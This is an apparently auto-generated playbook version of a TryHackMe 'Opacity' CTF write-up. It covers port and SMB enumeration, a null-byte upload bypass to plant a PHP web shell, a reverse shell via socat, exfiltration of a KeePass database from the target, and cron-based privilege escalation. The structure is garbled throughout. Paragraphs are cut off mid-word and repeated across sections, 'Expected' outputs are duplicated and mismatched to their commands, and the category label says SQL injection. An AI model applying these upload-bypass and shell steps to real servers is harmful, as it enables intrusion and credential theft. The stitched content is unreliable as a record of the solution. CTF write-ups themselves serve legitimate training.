# Opacity

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-98149BBF6B8470BD`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Opacity/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Opacity/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Opacity room, you'll learn: File upload vulnerability and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe Opacity room, you'll learn: File upload vulnerability and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Opacity and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- SMB on Port 139,445
- HTTP on Port 80
- HTTP on Port 80 (command 2)

## Tools

gobuster, curl, wget, socat, python, file, john

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 3 ports are opened: Open Ports | Service 22 | OpenSSH 8.2p1 Ubuntu 80 | Apache httpd 2.4.41 ((Ubuntu)) 139,445 | Samba smbd 4.6.2

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:15:14(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:15:21(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT    STATE SERVICE     REASON  VERSION
22/tcp  open  ssh         syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 0fee2910d98e8c53e64de3670c6ebee3 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCa4rFv9bD2hlJ8EgxU6clOj6v7GMUIjfAr7fzckrKGPnvxQA3ikvRKouMMUiYThvvfM7gOORL5sicN3qHS8cmRsLFjQVGyNL6/nb+MyfUJlUYk4WGJYXekoP5CLhwGqH/yKDXzdm1g8LR6afYw8fSehE7FM9AvXMXqvj+/WoC209pWu/s5uy31nBDYYfRP8VG3YEJqMTBgYQIk1RD+Q6qZya1RQDnQx6qLy1jkbrgRU9mnfhizLVsqZyXuoEYdnpGn9ogXi5A0McDmJF3hh0p01+KF2/+GbKjJrGNylgYtU1/W+WAoFSPE41VF7NSXbDRba0WIH5RmS0MDDFTy9tbKB33sG9Ct6bHbpZCFnxBi3toM3oBKYVDfbpbDJr9/zEI1R9ToU7t+RH6V0zrljb/cONTQCANYxESHWVD+zH/yZGO4RwDCou/ytSYCrnjZ6jHjJ9TWVkRpVjR7VAV8BnsS6egCYBOJqybxW2m

### analysis: SMB on Port 139,445

In here, we can use enum4linux to enumerate SMB service in Linux: Found local user: sysadmin We could try to brute force that sysadmin user's password. However, I tried to brute force SMB and SSH with that username, but no dice...

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:17:48(HKT)]
└> enum4linux $RHOSTS
[...]
 =================================( Share Enumeration on {target_ip} )=================================

smbXcli_negprot_smb1_done: No compatible protocol selected by server.

	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	IPC$            IPC       IPC Service (opacity server (Samba, Ubuntu))
Reconnecting with SMB1 for workgroup listing.
protocol negotiation failed: NT_STATUS_INVALID_NETWORK_RESPONSE
Unable to connect with SMB1 -- no workgroup available

[+] Attempting to map shares on {target_ip}

//{target_ip}/print$	Mapping: DENIED Listing: N/A Writing: N/A

[E] Can't understand response:

NT_STATUS_OBJECT_NAME_NOT_FOUND listing \*
//{target_ip}/IPC$	Mapping: N/A Listing: N/A Writing: N/A
[...]
[+] Enumerating users using SID S-1-22-1 and logon username '', password ''

S-1-22-1-1000 Unix User\sysadmin (Local User)

### analysis: HTTP on Port 80

Add a new host to /etc/hosts: Home page: When we go to /, it'll redirect us to /login.php. Let's enumerate hidden directories and files via gobuster! Found interesting directory: /cloud In /login.php, we can try to test SQL injection, and see if we can bypass the authentication: Nope. Alrightly, let's move on to /cloud: In here, we can upload an image via an *external URL*! Hmm... I can smell some Remote File Inclusion (RFI), Server-Side Request Forgery (SSRF), Remote Code Execution via file upl

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:26:25(HKT)]
└> echo "$RHOSTS opacity.thm" | sudo tee -a /etc/hosts
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:28:33(HKT)]
└> gobuster dir -u http://opacity.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40
[...]
/css                  (Status: 301) [Size: 308] [--> http://opacity.thm/css/]
/server-status        (Status: 403) [Size: 276]
/cloud                (Status: 301) [Size: 310] [--> http://opacity.thm/cloud/]
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:34:19(HKT)]
└> gobuster dir -u http://opacity.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40
[...]
/index.php            (Status: 302) [Size: 0] [--> login.php]
/login.php            (Status: 200) [Size: 848]
/.htaccess            (Status: 403) [Size: 276]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/.                    (Status: 302) [Size: 0] [--> login.php]
/.html                (Status: 403) [Size: 276]
/.php                 (Status: 403) [Size: 276]
/.htpasswd            (Status: 403) [Size:

### analysis: HTTP on Port 80 (command 2)

Add a new host to /etc/hosts: Home page: When we go to /, it'll redirect us to /login.php. Let's enumerate hidden directories and files via gobuster! Found interesting directory: /cloud In /login.php, we can try to test SQL injection, and see if we can bypass the authentication: Nope. Alrightly, let's move on to /cloud: In here, we can upload an image via an *external URL*! Hmm... I can smell some Remote File Inclusion (RFI), Server-Side Request Forgery (SSRF), Remote Code Execution via file upl

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|15:02:11(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:28:33(HKT)]
└> gobuster dir -u http://opacity.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40
[...]
/css                  (Status: 301) [Size: 308] [--> http://opacity.thm/css/]
/server-status        (Status: 403) [Size: 276]
/cloud                (Status: 301) [Size: 310] [--> http://opacity.thm/cloud/]
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:34:19(HKT)]
└> gobuster dir -u http://opacity.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40
[...]
/index.php            (Status: 302) [Size: 0] [--> login.php]
/login.php            (Status: 200) [Size: 848]
/.htaccess            (Status: 403) [Size: 276]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/.                    (Status: 302) [Size: 0] [--> login.php]
/.html                (Status: 403) [Size: 276]
/.php                 (Status: 403) [Size: 276]
/.htpasswd            (Status: 403) [Size:

### analysis: HTTP on Port 80 (command 3)

Add a new host to /etc/hosts: Home page: When we go to /, it'll redirect us to /login.php. Let's enumerate hidden directories and files via gobuster! Found interesting directory: /cloud In /login.php, we can try to test SQL injection, and see if we can bypass the authentication: Nope. Alrightly, let's move on to /cloud: In here, we can upload an image via an *external URL*! Hmm... I can smell some Remote File Inclusion (RFI), Server-Side Request Forgery (SSRF), Remote Code Execution via file upl

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|15:06:32(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
{target_ip} - - [27/Apr/2023 15:07:37] "GET /image.jpg HTTP/1.1" 200 -
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:28:33(HKT)]
└> gobuster dir -u http://opacity.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40
[...]
/css                  (Status: 301) [Size: 308] [--> http://opacity.thm/css/]
/server-status        (Status: 403) [Size: 276]
/cloud                (Status: 301) [Size: 310] [--> http://opacity.thm/cloud/]
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|14:34:19(HKT)]
└> gobuster dir -u http://opacity.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40
[...]
/index.php            (Status: 302) [Size: 0] [--> login.php]
/login.php            (Status: 200) [Size: 848]
/.htaccess            (Status: 403) [Size: 276]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/.                    (Status: 302) [Size: 0] [--> login.php]
/.html                (Status: 403) [Size: 276]
/.php                 (Status: 403) [Size: 276]
/.htpasswd            (Status: 403) [Size:

### exploitation: Initial Foothold

Now, what if we upload a PHP web shell?? No request coming from the target... That being said, there's some filter that filters out non image extensions. Hmm... Let's try using the null byte (%00) technique to bypass blacklist extension!! The file is uploaded!! However, when you try to reach for that file: It returns a 404 status code. After some testing, I realized that we don't have to change the web shell file name! We can just add the null byte in the form's input box! However, this still do

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|15:12:11(HKT)]
└> echo '' > webshell.php
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:02:03(HKT)]
└> curl http://opacity.thm/cloud/images/webshell.php --get --data-urlencode "cmd=id"  
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:11:00(HKT)]
└> socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4443
2023/04/27 16:11:23 socat[85159] N opening character device "/dev/pts/1" for reading and writing
2023/04/27 16:11:23 socat[85159] N listening on AF=2 0.0.0.0:4443
                                                                 2023/04/27 16:15:38 socat[85159] N accepting connection from AF=2 {target_ip}:37606 on AF=2 {target_ip}:4443
                                                                   2023/04/27 16:15:38 socat[85159] N starting data transfer loop with FDs [5,5] and [7,7]
                                               sh: 0: can't access tty; job control turned off
$ stty rows 23 columns 107
$ export TERM=xterm-256color
$ whoami;hostname;id;ip a
www-data
opacity
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00

### exploitation: Initial Foothold (command 2)

Now, what if we upload a PHP web shell?? No request coming from the target... That being said, there's some filter that filters out non image extensions. Hmm... Let's try using the null byte (%00) technique to bypass blacklist extension!! The file is uploaded!! However, when you try to reach for that file: It returns a 404 status code. After some testing, I realized that we don't have to change the web shell file name! We can just add the null byte in the form's input box! However, this still do

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|15:06:32(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
{target_ip} - - [27/Apr/2023 15:07:37] "GET /image.jpg HTTP/1.1" 200 -
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:02:03(HKT)]
└> curl http://opacity.thm/cloud/images/webshell.php --get --data-urlencode "cmd=id"  
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:11:00(HKT)]
└> socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4443
2023/04/27 16:11:23 socat[85159] N opening character device "/dev/pts/1" for reading and writing
2023/04/27 16:11:23 socat[85159] N listening on AF=2 0.0.0.0:4443
                                                                 2023/04/27 16:15:38 socat[85159] N accepting connection from AF=2 {target_ip}:37606 on AF=2 {target_ip}:4443
                                                                   2023/04/27 16:15:38 socat[85159] N starting data transfer loop with FDs [5,5] and [7,7]
                                               sh: 0: can't access tty; job control turned off
$ stty rows 23 columns 107
$ export TERM=xterm-256color
$ whoami;hostname;id;ip a
www-data
opacity
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00

### exploitation: Initial Foothold (command 3)

Now, what if we upload a PHP web shell?? No request coming from the target... That being said, there's some filter that filters out non image extensions. Hmm... Let's try using the null byte (%00) technique to bypass blacklist extension!! The file is uploaded!! However, when you try to reach for that file: It returns a 404 status code. After some testing, I realized that we don't have to change the web shell file name! We can just add the null byte in the form's input box! However, this still do

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|15:41:29(HKT)]
└> mv webshell.php "webshell.php%00.jpg"
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:02:03(HKT)]
└> curl http://opacity.thm/cloud/images/webshell.php --get --data-urlencode "cmd=id"  
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:11:00(HKT)]
└> socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4443
2023/04/27 16:11:23 socat[85159] N opening character device "/dev/pts/1" for reading and writing
2023/04/27 16:11:23 socat[85159] N listening on AF=2 0.0.0.0:4443
                                                                 2023/04/27 16:15:38 socat[85159] N accepting connection from AF=2 {target_ip}:37606 on AF=2 {target_ip}:4443
                                                                   2023/04/27 16:15:38 socat[85159] N starting data transfer loop with FDs [5,5] and [7,7]
                                               sh: 0: can't access tty; job control turned off
$ stty rows 23 columns 107
$ export TERM=xterm-256color
$ whoami;hostname;id;ip a
www-data
opacity
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00

### analysis: www-data to sysadmin

Now, we can do some basic enumeration! Found local user: sysadmin Found Keepass password database file in /opt Found backup.zip in /var/backups/ Found login credentials in /var/www/html/login.php Let's login in the /login.php! However, nothing weird here. Umm... Can we login as sysadmin with that password? Nope. Since the dataset.kdbx file in /opt is the most interesting thing, let's transfer that file: Hmm... I wonder if can we open that database, and view some passwords! According to HackTrick

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:20:21(HKT)]
└> ssh sysadmin@$RHOSTS
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:VdW4fa9h5tyPlpiJ8i9kyr+MCvLbz7p4RgOGPbWM7Nw.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
sysadmin@{target_ip}'s password:
<REDACTED_SECRET> denied, please try again.
```

**Expected:** www-data@opacity:/var/www/html/cloud/images$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
sysadmin:x:1000:1000:sysadmin:/home/sysadmin:/bin/bash
...
www-data@opacity:/var/www/html/cloud/images$ ls -lah /opt
total 12K
drwxr-xr-x  2 root     root     4.0K Jul 26  2022 .
drwxr-xr-x 19 root     root     4.0K Jul 26  2022 ..
-rwxrwxr-x  1 sysadmin sysadmin 1.6K Jul  8  2022 dataset.kdbx
www-data@opacity:/var/www/html/cloud/images$ file /opt/dataset.kdbx 
/opt/dataset.kdbx: Keepass password database 2.x KDBX
...
www-data@opacity:/var/www/html/cloud/images$ ls -lah /var/backups/
total 844K
drwxr-xr-x  2 root root 4.0K Apr 27 08:24 .
drwxr-xr-x 14 root root 4.0K Jul 26  2022 ..
-rw-r--r--  1 root root  50K Apr 27 06:25 alternatives.tar.0
-rw-r--r--  1 root root  40K Feb 22 08:04 apt.extended_states.0
-rw-r--r--  1 root root 4.3K Jul 26  2022 apt.extended_states.1.gz
-rw-r--r--  1 root root  34K Apr 27 08:24 backup.zip
[...]
...
 '{Redacted}','root' => '{Redacted}','administr

### analysis: www-data to sysadmin (command 2)

Now, we can do some basic enumeration! Found local user: sysadmin Found Keepass password database file in /opt Found backup.zip in /var/backups/ Found login credentials in /var/www/html/login.php Let's login in the /login.php! However, nothing weird here. Umm... Can we login as sysadmin with that password? Nope. Since the dataset.kdbx file in /opt is the most interesting thing, let's transfer that file: Hmm... I wonder if can we open that database, and view some passwords! According to HackTrick

```bash
www-data@opacity:/var/www/html/cloud/images$ cd /opt
www-data@opacity:/opt$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

**Expected:** www-data@opacity:/var/www/html/cloud/images$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
sysadmin:x:1000:1000:sysadmin:/home/sysadmin:/bin/bash
...
www-data@opacity:/var/www/html/cloud/images$ ls -lah /opt
total 12K
drwxr-xr-x  2 root     root     4.0K Jul 26  2022 .
drwxr-xr-x 19 root     root     4.0K Jul 26  2022 ..
-rwxrwxr-x  1 sysadmin sysadmin 1.6K Jul  8  2022 dataset.kdbx
www-data@opacity:/var/www/html/cloud/images$ file /opt/dataset.kdbx 
/opt/dataset.kdbx: Keepass password database 2.x KDBX
...
www-data@opacity:/var/www/html/cloud/images$ ls -lah /var/backups/
total 844K
drwxr-xr-x  2 root root 4.0K Apr 27 08:24 .
drwxr-xr-x 14 root root 4.0K Jul 26  2022 ..
-rw-r--r--  1 root root  50K Apr 27 06:25 alternatives.tar.0
-rw-r--r--  1 root root  40K Feb 22 08:04 apt.extended_states.0
-rw-r--r--  1 root root 4.3K Jul 26  2022 apt.extended_states.1.gz
-rw-r--r--  1 root root  34K Apr 27 08:24 backup.zip
[...]
...
 '{Redacted}','root' => '{Redacted}','administr

### analysis: www-data to sysadmin (command 3)

Now, we can do some basic enumeration! Found local user: sysadmin Found Keepass password database file in /opt Found backup.zip in /var/backups/ Found login credentials in /var/www/html/login.php Let's login in the /login.php! However, nothing weird here. Umm... Can we login as sysadmin with that password? Nope. Since the dataset.kdbx file in /opt is the most interesting thing, let's transfer that file: Hmm... I wonder if can we open that database, and view some passwords! According to HackTrick

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:32:43(HKT)]
└> wget http://$RHOSTS:8000/dataset.kdbx
┌[siunam♥earth]-(~/ctf/thm/ctf/Opacity)-[2023.04.27|16:33:06(HKT)]
└> file dataset.kdbx
dataset.kdbx: Keepass password database 2.x KDBX
```

**Expected:** www-data@opacity:/var/www/html/cloud/images$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
sysadmin:x:1000:1000:sysadmin:/home/sysadmin:/bin/bash
...
www-data@opacity:/var/www/html/cloud/images$ ls -lah /opt
total 12K
drwxr-xr-x  2 root     root     4.0K Jul 26  2022 .
drwxr-xr-x 19 root     root     4.0K Jul 26  2022 ..
-rwxrwxr-x  1 sysadmin sysadmin 1.6K Jul  8  2022 dataset.kdbx
www-data@opacity:/var/www/html/cloud/images$ file /opt/dataset.kdbx 
/opt/dataset.kdbx: Keepass password database 2.x KDBX
...
www-data@opacity:/var/www/html/cloud/images$ ls -lah /var/backups/
total 844K
drwxr-xr-x  2 root root 4.0K Apr 27 08:24 .
drwxr-xr-x 14 root root 4.0K Jul 26  2022 ..
-rw-r--r--  1 root root  50K Apr 27 06:25 alternatives.tar.0
-rw-r--r--  1 root root  40K Feb 22 08:04 apt.extended_states.0
-rw-r--r--  1 root root 4.3K Jul 26  2022 apt.extended_states.1.gz
-rw-r--r--  1 root root  34K Apr 27 08:24 backup.zip
[...]
...
 '{Redacted}','root' => '{Redacted}','administr

### analysis: sysadmin to root

In the sysadmin's home directory, we see a sussy directory: /home/sysadmin/scripts/script.php: What this PHP script does is to backup everything in /home/sysadmin/scripts to /var/backups/backup.zip, and remove everything in /var/www/html/cloud/images after some period of time. Hmm... How does this PHP script being run? Let's use pspy to check any cronjob is running with that script: So my guessing is correct. Every minute there's a cronjob is running, and it's executing the script.php in /home/s

```php
isDir() ?  rmdir($file) : unlink($file);
    }
}
?>
```

**Expected:** sysadmin@opacity:~$ ls -lah
[...]
drwxr-xr-x 3 root     root     4.0K Jul  8  2022 scripts
[...]
sysadmin@opacity:~$ ls -lah scripts/
total 16K
drwxr-xr-x 3 root     root     4.0K Jul  8  2022 .
drwxr-xr-x 6 sysadmin sysadmin 4.0K Feb 22 08:16 ..
drwxr-xr-x 2 sysadmin root     4.0K Jul 26  2022 lib
-rw-r----- 1 root     sysadmin  519 Jul  8  2022 script.php
...
sysadmin@opacity:~$ wget http://{target_ip}/pspy64 -O /tmp/pspy;chmod +x /tmp/pspy;/tmp/pspy
[...]
2023/04/27 09:00:01 CMD: UID=0    PID=3958   | /usr/sbin/CRON -f 
2023/04/27 09:00:01 CMD: UID=0    PID=3960   | /usr/bin/php /home/sysadmin/scripts/script.php 
2023/04/27 09:00:01 CMD: UID=0    PID=3959   | /bin/sh -c /usr/bin/php /home/sysadmin/scripts/script.php
[...]
2023/04/27 09:01:01 CMD: UID=0    PID=3962   | /bin/sh -c /usr/bin/php /home/sysadmin/scripts/script.php 
2023/04/27 09:01:01 CMD: UID=0    PID=3961   | /usr/sbin/CRON -f 
2023/04/27 09:01:01 CMD: UID=0    PID=3963   | /usr/bin/php /home/sysadmin/scripts/script.php
...
sysadmin@opacity:~$ ls -lah scripts/lib/
total 132K
drwxr-xr-x 2 sysadmin root 4.0K Jul 26  2022 .
drwxr-xr-x 3 root     root 4.0K Jul  8  2022 ..
-rw-r--r-- 1 root     root 9.3K Jul 26  2022 app

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Opacity/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Opacity/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
